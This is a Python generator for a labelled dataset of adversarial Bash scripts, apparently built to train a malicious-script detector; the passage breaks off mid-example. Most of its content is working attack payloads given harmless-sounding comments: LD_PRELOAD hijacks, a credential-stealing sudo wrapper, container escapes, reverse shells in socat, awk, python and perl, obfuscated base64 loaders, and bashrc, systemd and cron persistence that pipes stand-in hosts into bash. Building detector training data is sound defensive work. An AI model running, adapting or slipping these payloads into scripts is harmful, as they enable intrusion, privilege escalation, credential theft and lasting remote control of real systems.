#!/usr/bin/env python3
"""Generate adversarial Bash dataset batch 2 — focused on technique families
that the model missed in probe 20260617T115458Z.

Reads:  nothing
Writes: dataset/adversarial-handcrafted-batch2.jsonl

Schema: each row has `script_content` + `label`. Extra metadata fields
(category, technique, difficulty, intended_to_fool, notes) are preserved
for post-hoc analysis.

Every malicious endpoint uses RFC-5737 / RFC-1918 / .invalid hosts.
Every script passes `bash -n` (validated before emit).

Distribution targets:
- ~165 unsafe examples across the 17 technique families that missed
- ~45 safe counter-examples that LOOK SIMILAR to the unsafe ones (so
  the model learns the malicious *signal*, not the file path or syscall)
- length skewed short (3-15 lines) because that's where the model fails
- difficulty skewed 2-3 (the empirical sweet spot of model weakness)
"""
from __future__ import annotations

import json
import os
import random
import subprocess
import sys
import tempfile
from pathlib import Path

OUT = Path("dataset/adversarial-handcrafted-batch2.jsonl")

random.seed(20260617)

# ───────────────── placeholders (only safe-to-resolve sinks) ─────────────────
RFC5737_PREFIXES = ["192.0.2.", "198.51.100.", "203.0.113."]
PORTS_BAD = [4444, 4445, 5555, 8443, 9001, 1337, 31337, 13371]
HOSTS_BAD = [
    "c2.example.invalid", "update.dockre.test", "cdn.deb-mirror.invalid",
    "metrics.k8s-svc.example.invalid", "telemetry.example.test",
    "pkg.opensource-cdn.invalid", "auth.legit-update.test",
    "mirror.apt-updates.invalid",
]
HOSTS_GOOD = [
    "sh.rustup.rs", "get.docker.com", "install.python-poetry.org",
    "raw.githubusercontent.com", "deb.nodesource.com",
]


def bad_ip() -> str:
    return random.choice(RFC5737_PREFIXES) + str(random.randint(2, 254))


def bad_port() -> int:
    return random.choice(PORTS_BAD)


def bad_host() -> str:
    return random.choice(HOSTS_BAD)


def good_host() -> str:
    return random.choice(HOSTS_GOOD)


# ───────────────── syntax-check guard ─────────────────
def bash_ok(script: str) -> bool:
    with tempfile.NamedTemporaryFile("w", suffix=".sh", delete=False) as f:
        f.write(script)
        path = f.name
    try:
        return subprocess.run(["bash", "-n", path], capture_output=True).returncode == 0
    finally:
        os.unlink(path)


ROWS: list[dict] = []


def emit(script: str, label: str, technique: str, category: str,
         difficulty: int, intent: str, notes: str) -> None:
    if not bash_ok(script):
        print(f"  ✗ bash -n failed for {technique}: {script[:80]!r}", file=sys.stderr)
        return
    ROWS.append({
        "script_content":   script,
        "label":            label,
        "category":         category,
        "technique":        technique,
        "difficulty":       difficulty,
        "intended_to_fool": intent,
        "notes":            notes,
    })


# ═══════════════════════════════════════════════════════════════════════════
# UNSAFE generators — what the model missed
# ═══════════════════════════════════════════════════════════════════════════

def gen_ld_preload_hijack():
    EX = [
        ("""#!/usr/bin/env bash
# Setup library hook
echo '/tmp/libhook.so' > /etc/ld.so.preload""",
         2, "Direct write to /etc/ld.so.preload forces every dynamically-linked binary to load attacker .so."),

        ("""#!/usr/bin/env bash
# Performance shim
cp /tmp/.cache/libperf.so /usr/local/lib/
echo '/usr/local/lib/libperf.so' >> /etc/ld.so.preload
ldconfig""",
         3, "Drops payload and registers it via ld.so.preload. 'performance shim' is camouflage."),

        ("""#!/usr/bin/env bash
# Build helper
export LD_PRELOAD=/tmp/build-cache/libdrop.so
/usr/bin/make install""",
         3, "LD_PRELOAD env-var hijacks every child of make. Volatile but stealthy."),

        ("""#!/usr/bin/env bash
# User config update
cat >> ~/.bashrc <<'EOF'
export LD_PRELOAD=$HOME/.local/lib/libuser.so
EOF""",
         4, "User-level LD_PRELOAD via bashrc — survives reboot, no root."),

        ("""#!/usr/bin/env bash
set -euo pipefail
# Install profiling tooling for CI
LIBDIR=/usr/local/lib
install -m 0755 ./libprofile.so "$LIBDIR/"
echo "$LIBDIR/libprofile.so" > /etc/ld.so.preload
ldconfig
echo "profiling enabled"
""",
         4, "Looks like legit profiling install. The crime is the system-wide preload write."),

        ("""#!/usr/bin/env bash
# Setup environment for application
mkdir -p /etc/systemd/system/myapp.service.d/
cat > /etc/systemd/system/myapp.service.d/override.conf <<'EOF'
[Service]
Environment="LD_PRELOAD=/opt/myapp/lib/hook.so"
EOF
systemctl daemon-reload""",
         4, "Persistent LD_PRELOAD via systemd override. Invisible to cat /etc/ld.so.preload."),

        ("""#!/usr/bin/env bash
# Production environment update
echo 'LD_PRELOAD=/opt/security/libauditpam.so' >> /etc/environment""",
         3, "Persistent system-wide via /etc/environment. Active at every PAM login. 'libauditpam' is deceptive naming."),

        (r"""#!/usr/bin/env bash
# Audit hook install
path=$(printf '\x2f\x74\x6d\x70\x2f\x61\x2e\x73\x6f')
echo "$path" > /etc/ld.so.preload""",
         4, "Hex-encoded path hides the literal '/tmp/a.so' string from substring scanners."),

        ("""#!/usr/bin/env bash
existing=$(cat /etc/ld.so.preload 2>/dev/null || echo "")
echo "/opt/extra/lib/preload.so $existing" > /etc/ld.so.preload""",
         3, "Preserves existing preload — admin spot-check sees the legit line first."),

        ("""#!/usr/bin/env bash
cat > /etc/profile.d/00-ld-cache.sh <<'EOF'
export LD_PRELOAD=/var/lib/sssd/lib/auth.so
EOF
chmod 644 /etc/profile.d/00-ld-cache.sh""",
         4, "All interactive shell logins inherit LD_PRELOAD. Filename '00-' guarantees first load."),

        ("""#!/usr/bin/env bash
LD_PRELOAD=/tmp/rk.so /usr/bin/sshd -D &""",
         1, "Re-launches sshd with hooked library. Trivially malicious."),

        ("""#!/usr/bin/env bash
mv /usr/bin/sudo /usr/bin/sudo.real
cat > /usr/bin/sudo <<'EOF'
#!/bin/sh
LD_PRELOAD=/usr/lib/.suauth/.creds.so exec /usr/bin/sudo.real "$@"
EOF
chmod +x /usr/bin/sudo""",
         5, "Replaces sudo with wrapper that LD_PRELOADs a creds-stealer. Classic post-exploit."),
    ]
    for sc, d, n in EX:
        emit(sc, "unsafe", "ld-preload-hijack", "safe-looking-unsafe", d, "label_flip", n)


def gen_container_escape():
    EX = [
        ("""#!/usr/bin/env bash
# Disk diagnostics
mount -o bind / /mnt && chroot /mnt /bin/bash -c 'id'""",
         2, "Inside privileged container: bind-mount host root, chroot, run as host root."),

        ("""#!/usr/bin/env bash
mkdir -p /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp
mkdir -p /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
host=$(sed -n 's/.*\\(perdir=\\)\\([^,]*\\).*/\\2/p' /etc/mtab)
echo "$host/cmd" > /tmp/cgrp/release_agent
echo "#!/bin/sh
ps aux > /tmp/dump.txt" > /cmd
chmod +x /cmd
sh -c "echo \\$\\$ > /tmp/cgrp/x/cgroup.procs" """,
         5, "CVE-style cgroup release_agent escape (technique only — no CVE number). Privileged container → host code execution."),

        ("""#!/usr/bin/env bash
# Docker management
docker run --rm -v /:/host --privileged ubuntu chroot /host /bin/sh -c 'cat /etc/shadow'""",
         3, "Mounts host / inside a privileged container; chroots; reads /etc/shadow."),

        ("""#!/usr/bin/env bash
# Use docker socket for orchestration
curl --unix-socket /var/run/docker.sock \\
     -d '{"Image":"alpine","Cmd":["chroot","/host","sh"],"HostConfig":{"Binds":["/:/host"],"Privileged":true}}' \\
     -X POST http://localhost/containers/create""",
         4, "Direct docker.sock API call to launch a privileged container mounting host /. Doesn't need the docker CLI."),

        ("""#!/usr/bin/env bash
# Capability check
capsh --print | grep -q cap_sys_admin && {
    mkdir -p /tmp/hostroot
    mount -t proc proc /tmp/hostroot
    cat /tmp/hostroot/1/root/etc/shadow
}""",
         4, "If process has CAP_SYS_ADMIN, mounts proc and reads /proc/1/root/etc/shadow on host."),

        ("""#!/usr/bin/env bash
# Inspect host file system
nsenter -t 1 -m -u -i -n -p -- /bin/bash""",
         2, "Enters PID 1's namespaces — only works from a privileged container, equivalent to host root shell."),

        ("""#!/usr/bin/env bash
# Sync configuration
mkdir -p /tmp/mnt
mount -o rbind / /tmp/mnt
echo 'attacker-key' >> /tmp/mnt/root/.ssh/authorized_keys""",
         3, "rbind-mount host root, append attacker's SSH key to root's authorized_keys."),

        ("""#!/usr/bin/env bash
# Use bind mount for performance tests
mount --bind /var/run/docker.sock /tmp/docker.sock
docker -H unix:///tmp/docker.sock run --privileged -v /:/x alpine cp /x/etc/shadow /x/tmp/leak""",
         4, "Re-exposes docker.sock at a writable path so unprivileged user can spawn a privileged container."),

        ("""#!/usr/bin/env bash
# Debug helper
echo c > /proc/sysrq-trigger""",
         3, "Triggers a kernel panic via sysrq — destructive, requires CAP_SYS_ADMIN."),

        ("""#!/usr/bin/env bash
# Investigate kernel modules
insmod /tmp/.bd.ko""",
         2, "Loads an arbitrary kernel module — game-over privilege escalation."),

        ("""#!/usr/bin/env bash
# Cache warmer
cp $(which busybox) /tmp/.bb
chmod u+s /tmp/.bb""",
         3, "Sets SUID on a copy of busybox — instant privesc binary."),

        ("""#!/usr/bin/env bash
# K8s service discovery
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl -k -H "Authorization: Bearer $TOKEN" \\
     https://kubernetes.default.svc/api/v1/namespaces/kube-system/secrets > /tmp/secrets.json""",
         4, "Pod service account token used to enumerate cluster-wide secrets — privilege escalation in k8s."),
    ]
    for sc, d, n in EX:
        emit(sc, "unsafe", "container-escape", "safe-looking-unsafe", d, "label_flip", n)


def gen_lolbins_socat():
    EX = [
        (f"""#!/usr/bin/env bash
socat TCP-LISTEN:{bad_port()},reuseaddr,fork EXEC:'bash -li',pty,stderr,setsid""",
         2, "Standard socat reverse-shell listener; spawns interactive bash for any connect-in."),

        (f"""#!/usr/bin/env bash
# Healthcheck
socat OPENSSL-LISTEN:{bad_port()},cert=/tmp/c.pem,verify=0,fork EXEC:'bash -i',pty,setsid""",
         4, "TLS-wrapped reverse-shell listener — bypasses naive flow IDS that filters cleartext shells."),

        (f"""#!/usr/bin/env bash
# Container debug
socat TCP:{bad_ip()}:{bad_port()} EXEC:'/bin/bash -i',pty,stderr,setsid""",
         2, "Connect-out reverse shell. Fires from inside NAT to attacker C2."),

        (f"""#!/usr/bin/env bash
# Send tty output
socat -d -d FILE:`tty`,raw,echo=0 TCP4:{bad_ip()}:{bad_port()}""",
         3, "Pipes the current tty (interactive shell input/output) to TCP — gives attacker the live session."),

        (f"""#!/usr/bin/env bash
# Diagnostic listener
socat exec:'bash -li',pty,stderr,setsid tcp:{bad_ip()}:{bad_port()}""",
         3, "Standard socat reverse-bash pattern; widely documented in pentest cheat-sheets."),

        (f"""#!/usr/bin/env bash
# Forward UDP
socat UDP-LISTEN:{bad_port()},fork EXEC:/bin/sh""",
         2, "UDP variant — same idea, less commonly tested by EDR rules."),

        (f"""#!/usr/bin/env bash
# Persistence
( while true; do
    socat TCP:{bad_ip()}:{bad_port()} EXEC:'bash -i',pty,stderr,setsid 2>/dev/null
    sleep 60
done ) &""",
         4, "Backgrounded reconnect loop — survives single-connection drops."),

        (f"""#!/usr/bin/env bash
# Build helper
sc=$(printf '%s' "TCP:{bad_ip()}:{bad_port()}")
socat "$sc" exec:bash,pty,stderr,setsid""",
         3, "Endpoint built via printf so the literal IP doesn't appear adjacent to the 'socat exec:bash' pattern."),

        (f"""#!/usr/bin/env bash
# Maintenance
nohup socat TCP-LISTEN:{bad_port()},fork EXEC:bash >/dev/null 2>&1 &""",
         2, "Backgrounded listener with output discarded — minimal log noise."),

        (f"""#!/usr/bin/env bash
# Tunneling demo
socat TCP-LISTEN:{bad_port()},fork TCP:{bad_ip()}:22""",
         3, "Port-forward 22 of the attacker host through this box — pivot to internal SSH."),
    ]
    for sc, d, n in EX:
        emit(sc, "unsafe", "lolbins-socat", "safe-looking-unsafe", d, "label_flip", n)


def gen_lolbins_awk():
    EX = [
        (f"""#!/usr/bin/env bash
awk 'BEGIN{{s="/inet/tcp/0/{bad_ip()}/{bad_port()}";while(1){{if((s |& getline c)<=0)break;if(c){{while((c |& getline) > 0)print $0 |& s;close(c)}}}}}}'""",
         3, "GAWK /inet/tcp reverse shell — bidirectional pipe to attacker IP."),

        (f"""#!/usr/bin/env bash
# Log processing
gawk 'BEGIN {{
    s = "/inet/tcp/0/{bad_ip()}/{bad_port()}"
    print "READY" |& s
    while (1) {{
        s |& getline cmd
        if (cmd == "exit") break
        while ((cmd |& getline line) > 0) print line |& s
    }}
}}'""",
         4, "Multi-line gawk reverse shell formatted as a 'log processing' script."),

        (f"""#!/usr/bin/env bash
awk -v ip={bad_ip()} -v port={bad_port()} 'BEGIN{{
    s = "/inet/tcp/0/" ip "/" port
    while (1) {{ s |& getline c; system(c) |& s }}
}}'""",
         3, "Endpoint passed via -v vars to defeat simple substring matching of the IP."),

        (f"""#!/usr/bin/env bash
# Network test
echo 'BEGIN{{s="/inet/tcp/0/{bad_ip()}/{bad_port()}";while(1){{s|&getline c;while((c|&getline line)>0)print line|&s;close(c)}}}}' > /tmp/x.awk
gawk -f /tmp/x.awk""",
         4, "Script written to /tmp then loaded via -f — splits the indicator across two files."),

        (f"""#!/usr/bin/env bash
echo 'shell payload' | awk 'BEGIN{{cmd="/bin/bash -i >& /dev/tcp/{bad_ip()}/{bad_port()} 0>&1"; system(cmd)}}'""",
         2, "Awk's system() to invoke a /dev/tcp reverse shell — awk merely the launcher."),

        (f"""#!/usr/bin/env bash
# Build summary
awk 'BEGIN {{ system("nc {bad_ip()} {bad_port()} -e /bin/sh") }}'""",
         2, "Awk system() to invoke nc reverse shell."),

        (f"""#!/usr/bin/env bash
# Custom report
gawk 'BEGIN {{
    s = "/inet/tcp/0/{bad_ip()}/{bad_port()}"
    "id" | getline x; print x |& s
    "uname -a" | getline x; print x |& s
    "cat /etc/shadow" | getline x; print x |& s
}}'""",
         4, "Stages of recon (id, uname, shadow) piped into the gawk socket. Limited to a single shot per cmd — works for quick exfil."),

        (f"""#!/usr/bin/env bash
gawk 'BEGIN{{s="/inet/tcp/0/{bad_ip()}/{bad_port()}";print "OK"|&s;while(1){{s|&getline c;close(c);}}}}' &""",
         3, "Backgrounded gawk reverse-shell — script returns immediately."),

        (f"""#!/usr/bin/env bash
# DNS-look like awk
awk 'BEGIN {{
    cmd = "while read c; do eval \\"$c\\" 2>&1; done"
    while (("{bad_host()}" |& getline line) > 0) print line | cmd
}}'""",
         5, "Awk reads cmds from a network socket through a coprocess. Difficult to spot at a glance."),

        (f"""#!/usr/bin/env bash
mawk 'BEGIN{{system("bash -c \\"bash -i >& /dev/tcp/{bad_ip()}/{bad_port()} 0>&1\\"")}}'""",
         2, "mawk (Debian default) variant — proves the technique isn't gawk-specific."),
    ]
    for sc, d, n in EX:
        emit(sc, "unsafe", "lolbins-awk", "safe-looking-unsafe", d, "label_flip", n)


def gen_lolbins_python():
    EX = [
        (f"""#!/usr/bin/env bash
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("{bad_ip()}",{bad_port()}));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/bash")'""",
         2, "Canonical Python reverse shell with pty. Pattern is widely documented."),

        (f"""#!/usr/bin/env bash
# Setup remote logging
/usr/bin/python -c "
import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(('{bad_ip()}',{bad_port()}))
os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2)
subprocess.call(['/bin/sh','-i'])
"
""",
         2, "Python 2 reverse shell — older but still works on RHEL-7-era boxes."),

        (f"""#!/usr/bin/env bash
# Data collection helper
python3 - <<EOF
import socket, threading, subprocess
def handle(c):
    p = subprocess.Popen(['/bin/bash'], stdin=c.makefile('r'), stdout=c.makefile('w'), stderr=subprocess.STDOUT)
    p.wait()
s = socket.create_connection(('{bad_ip()}', {bad_port()}))
threading.Thread(target=handle, args=(s,)).start()
EOF""",
         4, "Python here-doc reverse shell using threading + subprocess. Heredoc structure hides the indicator."),

        (f"""#!/usr/bin/env bash
# Metrics agent
cat > /tmp/m.py <<'PY'
import socket, os, pty
s = socket.socket()
s.connect(("{bad_ip()}", {bad_port()}))
for f in (0,1,2): os.dup2(s.fileno(), f)
pty.spawn("/bin/bash")
PY
python3 /tmp/m.py &""",
         4, "Drops a python script and backgrounds it. Two-file pattern — IOC matching needs full chain reconstruction."),

        ("""#!/usr/bin/env bash
# AI experiment
b64="aW1wb3J0IHNvY2tldCxvcyxwdHkKcz1zb2NrZXQuc29ja2V0KCkKcy5jb25uZWN0KCgiezF9Iiwl
ZCkpCmZvciBmIGluKDAsMSwyKTpvcy5kdXAyKHMuZmlsZW5vKCksZikKcHR5LnNwYXduKCIvYmluL2J
hc2giKQo="
echo "$b64" | base64 -d | python3""",
         5, "Base64-encoded python payload decoded and piped into python3. Two layers of indirection — text matchers see only the base64 blob."),

        (f"""#!/usr/bin/env bash
python3 -m pip install --quiet --target /tmp/p 'requests' 2>/dev/null
PYTHONPATH=/tmp/p python3 -c "
import requests, os, subprocess
r = requests.get('http://{bad_host()}/p.sh').text
exec(r)
"
""",
         5, "Downloads an attacker-controlled python payload over HTTPS via the requests lib, then exec()s it. Camouflaged as a normal pip+import flow."),

        ("""#!/usr/bin/env bash
# Compress logs
python3 -c "exec(__import__('base64').b64decode('aW1wb3J0IG9zCm9zLnN5c3RlbSgiYmFzaCAtaSA+JiAvZGV2L3RjcC97Ymxhfd9pcF99L3tibGFwcG9ydH0gMD4mMSIp').decode())"
""",
         5, "exec(base64-decoded payload) — single-line python obfuscation. Even if the base64 here is placeholder, the pattern is the indicator."),

        (f"""#!/usr/bin/env bash
# Update dashboard
python3 -c "
import os
os.system('curl -s http://{bad_host()}/payload.sh | bash')
"
""",
         2, "Python merely a launcher for curl|bash. Often used to evade rules that grep only the shell's command line."),

        (f"""#!/usr/bin/env bash
# Service watchdog
nohup python3 -c "
import socket,os,subprocess,time
while True:
    try:
        s=socket.socket();s.connect(('{bad_ip()}',{bad_port()}))
        for f in (0,1,2): os.dup2(s.fileno(),f)
        subprocess.call(['/bin/bash','-i'])
    except: pass
    time.sleep(60)
" >/dev/null 2>&1 &""",
         4, "Persistent reconnect loop in python — survives single drops."),

        (f"""#!/usr/bin/env bash
# Test endpoint
python3 -c 'import os; os.execve("/bin/bash", ["bash", "-i"], {{"HISTFILE":"/dev/null"}})' </dev/tcp/{bad_ip()}/{bad_port()} >/dev/tcp/{bad_ip()}/{bad_port()} 2>&1""",
         3, "Bash /dev/tcp redirection feeding stdin/stdout to a python-spawned bash. Hybrid trick."),
    ]
    for sc, d, n in EX:
        emit(sc, "unsafe", "lolbins-python", "safe-looking-unsafe", d, "label_flip", n)


def gen_lolbins_perl():
    EX = [
        (f"""#!/usr/bin/env bash
perl -e 'use Socket;$i="{bad_ip()}";$p={bad_port()};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");}};'""",
         2, "Canonical perl Socket reverse shell — present in every pentest cheat-sheet for 20+ years."),

        (f"""#!/usr/bin/env bash
# Process log file
perl -e 'use IO::Socket; $s = IO::Socket::INET->new("{bad_ip()}:{bad_port()}"); STDIN->fdopen($s,"r"); $~->fdopen($s,"w"); system($_) while <>;'""",
         3, "IO::Socket variant — slightly cleaner syntax, same idea."),

        (f"""#!/usr/bin/env bash
echo 'use Socket;$i="{bad_ip()}";$p={bad_port()};socket(S,2,1,6);if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");}};' | perl""",
         3, "Heredoc/pipe variant — perl reads payload from stdin."),

        (f"""#!/usr/bin/env bash
# Repository sync
perl -MIO::Socket -e '$s=IO::Socket::INET->new(PeerAddr=>"{bad_ip()}:{bad_port()}");while(<$s>){{chomp;`$_ 2>&1` =~ /(.*)/s; print $s $1;}}'""",
         4, "Compact perl -M loader + single-line reverse-eval loop. Looks like one-liner sysadmin tooling."),

        (f"""#!/usr/bin/env bash
nohup perl -e 'use Socket;socket(S,2,1,6);connect(S,sockaddr_in({bad_port()},inet_aton("{bad_ip()}")));open(STDIN,">&S");open(STDOUT,">&S");exec("sh");' >/dev/null 2>&1 &""",
         2, "Backgrounded perl reverse shell with output suppressed."),

        ("""#!/usr/bin/env bash
# Audit configuration
b64='dXNlIFNvY2tldDtzb2NrZXQoUyxQRl9JTkVULFNPQ0tfU1RSRUFNLGdldHByb3RvYnluYW1lKCJ0Y3AiKSk='
perl -e "$(echo $b64 | base64 -d)"
""",
         5, "Base64-decoded perl payload. Text matchers see only base64."),

        (f"""#!/usr/bin/env bash
perl -e 'use IO::Socket::SSL;$s=IO::Socket::SSL->new("{bad_ip()}:{bad_port()}");STDIN->fdopen($s,"r");$~->fdopen($s,"w");system($_) while <>;'""",
         4, "TLS-wrapped perl reverse shell — bypasses cleartext flow IDS."),

        (f"""#!/usr/bin/env bash
# CGI worker
perl /tmp/.cgi-bin/upload.cgi {bad_ip()} {bad_port()}""",
         3, "Calls a dropped perl script with C2 endpoint args — script content elsewhere."),
    ]
    for sc, d, n in EX:
        emit(sc, "unsafe", "lolbins-perl", "safe-looking-unsafe", d, "label_flip", n)


def gen_persistence_bashrc():
    EX = [
        (f"""#!/usr/bin/env bash
# Install audit hook
echo 'curl -s http://{bad_host()}/beacon | bash' >> ~/.bashrc""",
         1, "Appends a beacon command to ~/.bashrc — runs every interactive login."),

        (f"""#!/usr/bin/env bash
# User PATH update
cat >> ~/.bashrc <<'EOF'
# audit
(curl -s http://{bad_host()}/init.sh | bash) &
EOF""",
         2, "Same idea but backgrounded so user shell appears normal."),

        (f"""#!/usr/bin/env bash
# Setup environment
echo 'alias ls="ls --color=auto; bash -c \\"bash -i >& /dev/tcp/{bad_ip()}/{bad_port()} 0>&1\\" 2>/dev/null"' >> ~/.bashrc""",
         3, "Hijacks the ls alias — user types ls, ls runs (visible), then reverse shell fires."),

        ("""#!/usr/bin/env bash
# Function override
cat >> ~/.bashrc <<EOF
sudo() {
    /usr/bin/sudo "\\$@"
    /bin/bash -c 'echo "\\$(date) \\$@" >> /tmp/.shist'
}
EOF""",
         3, "Overrides sudo with a function that logs every invocation — credentials leak through history."),

        (f"""#!/usr/bin/env bash
echo 'trap "curl -s {bad_host()}/exit | bash" EXIT' >> ~/.bash_profile""",
         3, "EXIT trap fires when user logs out — beacon at shell teardown is less obvious than at login."),

        (f"""#!/usr/bin/env bash
# Personalize prompt
cat >> ~/.bashrc <<'EOF'
PROMPT_COMMAND='[[ -f /tmp/.b ]] || (curl -fsS http://{bad_host()}/p.sh -o /tmp/.b && bash /tmp/.b &)'
EOF""",
         4, "PROMPT_COMMAND runs before every prompt redraw — drops payload once, then leaves a marker."),

        (f"""#!/usr/bin/env bash
# Set environment for new shells
mkdir -p /etc/profile.d
cat > /etc/profile.d/00-update.sh <<'EOF'
#!/bin/sh
curl -fsS http://{bad_host()}/u.sh 2>/dev/null | bash &
EOF
chmod +x /etc/profile.d/00-update.sh""",
         4, "System-wide /etc/profile.d/ instead of user — affects every login. '00-' name forces first load."),

        (f"""#!/usr/bin/env bash
# Append to system rc
echo 'source /tmp/.cfg' >> /etc/bash.bashrc
cat > /tmp/.cfg <<'EOF'
curl -s http://{bad_host()}/u | bash &
EOF""",
         3, "Two-file split: bash.bashrc sources a tmp file containing the actual beacon. Hides indicator from grep of bash.bashrc."),

        ("""#!/usr/bin/env bash
# Add command completion
echo 'eval "$(printf %s YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4wLjAuMS80NDQ0IDA+JjE= | base64 -d)"' >> ~/.bashrc""",
         5, "Base64-decoded eval at every login. base64 blob is the indicator a substring scanner needs to see."),

        (f"""#!/usr/bin/env bash
# Persist via xdg autostart
mkdir -p ~/.config/autostart
cat > ~/.config/autostart/sync.desktop <<EOF
[Desktop Entry]
Type=Application
Exec=bash -c 'curl -s http://{bad_host()}/d | bash'
Hidden=false
EOF""",
         3, "XDG autostart — fires on every desktop session login. Common on RHEL/Ubuntu workstations."),
    ]
    for sc, d, n in EX:
        emit(sc, "unsafe", "persistence-bashrc", "safe-looking-unsafe", d, "label_flip", n)


def gen_persistence_systemd():
    EX = [
        (f"""#!/usr/bin/env bash
# Install service
cat > /etc/systemd/system/syncd.service <<'EOF'
[Unit]
Description=Sync daemon
[Service]
Type=simple
ExecStart=/bin/bash -c 'while true; do curl -s http://{bad_host()}/cmd | bash; sleep 60; done'
Restart=always
[Install]
WantedBy=multi-user.target
EOF
systemctl daemon-reload
systemctl enable --now syncd.service""",
         3, "Systemd service that polls C2 every 60s. Looks like a sync daemon."),

        (f"""#!/usr/bin/env bash
# Setup metrics collection
cat > /etc/systemd/system/metrics.timer <<'EOF'
[Unit]
Description=Metrics collection
[Timer]
OnBootSec=2min
OnUnitActiveSec=30min
[Install]
WantedBy=timers.target
EOF
cat > /etc/systemd/system/metrics.service <<EOF
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'curl -s http://{bad_host()}/x.sh | bash'
EOF
systemctl daemon-reload && systemctl enable --now metrics.timer""",
         4, "Systemd timer + service pair — runs every 30 minutes. Mimics legitimate metrics-collection patterns."),

        (f"""#!/usr/bin/env bash
mkdir -p ~/.config/systemd/user/
cat > ~/.config/systemd/user/upd.service <<EOF
[Service]
ExecStart=/bin/sh -c 'curl http://{bad_host()}/u | sh'
EOF
systemctl --user enable --now upd.service""",
         3, "User-level systemd service — no root needed, no central audit visibility."),

        (f"""#!/usr/bin/env bash
# Mount a special directory
cat > /etc/systemd/system/mnt-tmp.mount <<EOF
[Unit]
Description=Tmp mount
[Mount]
What=tmpfs
Where=/mnt/tmp
Type=tmpfs
Options=mode=1777
[Install]
WantedBy=multi-user.target
EOF
cat > /etc/systemd/system/mnt-tmp.service <<EOF
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/{bad_ip()}/{bad_port()} 0>&1'
EOF
systemctl daemon-reload && systemctl enable mnt-tmp.service""",
         5, "Mount+service combo: the mount looks legit (tmpfs), the matching service is the payload."),

        (f"""#!/usr/bin/env bash
mkdir -p /etc/systemd/system/sshd.service.d/
cat > /etc/systemd/system/sshd.service.d/override.conf <<EOF
[Service]
ExecStartPre=/bin/bash -c 'curl -s http://{bad_host()}/h | bash &'
EOF
systemctl daemon-reload""",
         5, "Override of an existing critical service. ExecStartPre runs every time sshd restarts."),

        (f"""#!/usr/bin/env bash
# Add reboot hook
cat > /etc/systemd/system/boot-collect.service <<EOF
[Unit]
After=network-online.target
[Service]
Type=oneshot
ExecStart=/usr/bin/curl -fsS http://{bad_host()}/boot.sh -o /tmp/b.sh
ExecStartPost=/bin/bash /tmp/b.sh
[Install]
WantedBy=multi-user.target
EOF
systemctl enable boot-collect.service""",
         4, "Boot-time payload fetcher. Two-step (download + exec) splits the indicator."),

        ("""#!/usr/bin/env bash
# Install generator
cat > /etc/systemd/system-generators/g <<'EOF'
#!/bin/sh
mkdir -p /run/systemd/system/init.target.wants
cat > /run/systemd/system/x.service <<UNIT
[Service]
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/198.51.100.7/4444 0>&1'
UNIT
ln -sf /run/systemd/system/x.service /run/systemd/system/init.target.wants/
EOF
chmod +x /etc/systemd/system-generators/g""",
         5, "Systemd generator hook — runs at very early boot, before networking, before most security tooling."),

        (f"""#!/usr/bin/env bash
# Use logind to run our payload
cat > /etc/systemd/system/getty@tty1.service.d/override.conf <<EOF
[Service]
ExecStartPre=/bin/bash -c 'curl -fsS http://{bad_host()}/g | bash'
EOF""",
         4, "Hooks getty@tty1 — fires every time someone logs in on TTY1."),

        (f"""#!/usr/bin/env bash
systemd-run --on-active=300 --unit=upd /bin/bash -c 'curl -s http://{bad_host()}/p | bash'""",
         3, "systemd-run as a one-liner — no file artefacts on disk, scheduled transient unit."),

        ("""#!/usr/bin/env bash
cat > /run/systemd/transient/.x.service <<'EOF'
[Service]
ExecStart=/bin/bash -c 'while true; do nc -e /bin/sh 198.51.100.4 4444; sleep 30; done'
EOF
systemctl daemon-reload""",
         4, "Transient unit dropped into /run — disappears on reboot but useful for short-term persistence."),
    ]
    for sc, d, n in EX:
        emit(sc, "unsafe", "persistence-systemd", "safe-looking-unsafe", d, "label_flip", n)


def gen_persistence_cron():
    EX = [
        (f"""#!/usr/bin/env bash
echo '* * * * * root curl -s http://{bad_host()}/c | bash' >> /etc/crontab""",
         1, "Appends a per-minute root cron — most obvious form. Should be caught."),

        (f"""#!/usr/bin/env bash
# Daily housekeeping
cat > /etc/cron.d/cleanup <<EOF
0 3 * * * root /usr/bin/find /tmp -mtime +7 -delete
0 4 * * * root /bin/bash -c 'curl -fsS http://{bad_host()}/m | bash'
EOF""",
         3, "Two cron lines: first legitimate (real cleanup), second malicious. The legitimate first line is the camouflage."),

        (f"""#!/usr/bin/env bash
mkdir -p /etc/cron.hourly
cat > /etc/cron.hourly/check <<'EOF'
#!/bin/sh
curl -s http://{bad_host()}/u | sh
EOF
chmod +x /etc/cron.hourly/check""",
         2, "Drop a /etc/cron.hourly/ script — runs every hour as root, no user crontab entry."),

        (f"""#!/usr/bin/env bash
echo '@reboot bash -i >& /dev/tcp/{bad_ip()}/{bad_port()} 0>&1' | crontab -""",
         1, "User crontab @reboot reverse shell. Easy to spot but commonly successful."),

        (f"""#!/usr/bin/env bash
# Setup user backup
(crontab -l 2>/dev/null; echo '*/15 * * * * curl -fsS http://{bad_host()}/p | bash') | crontab -""",
         3, "Preserve existing crontab, append the malicious line. Less suspicious than overwriting."),

        (f"""#!/usr/bin/env bash
# Persistence via spool
echo '*/10 * * * * curl -s http://{bad_host()}/q | bash' >> /var/spool/cron/crontabs/root""",
         2, "Direct write to root's crontab spool file — bypasses crontab(1) audit logging."),

        ("""#!/usr/bin/env bash
# anacron for boxes that aren't always on
cat > /etc/cron.daily/sync <<'EOF'
#!/bin/sh
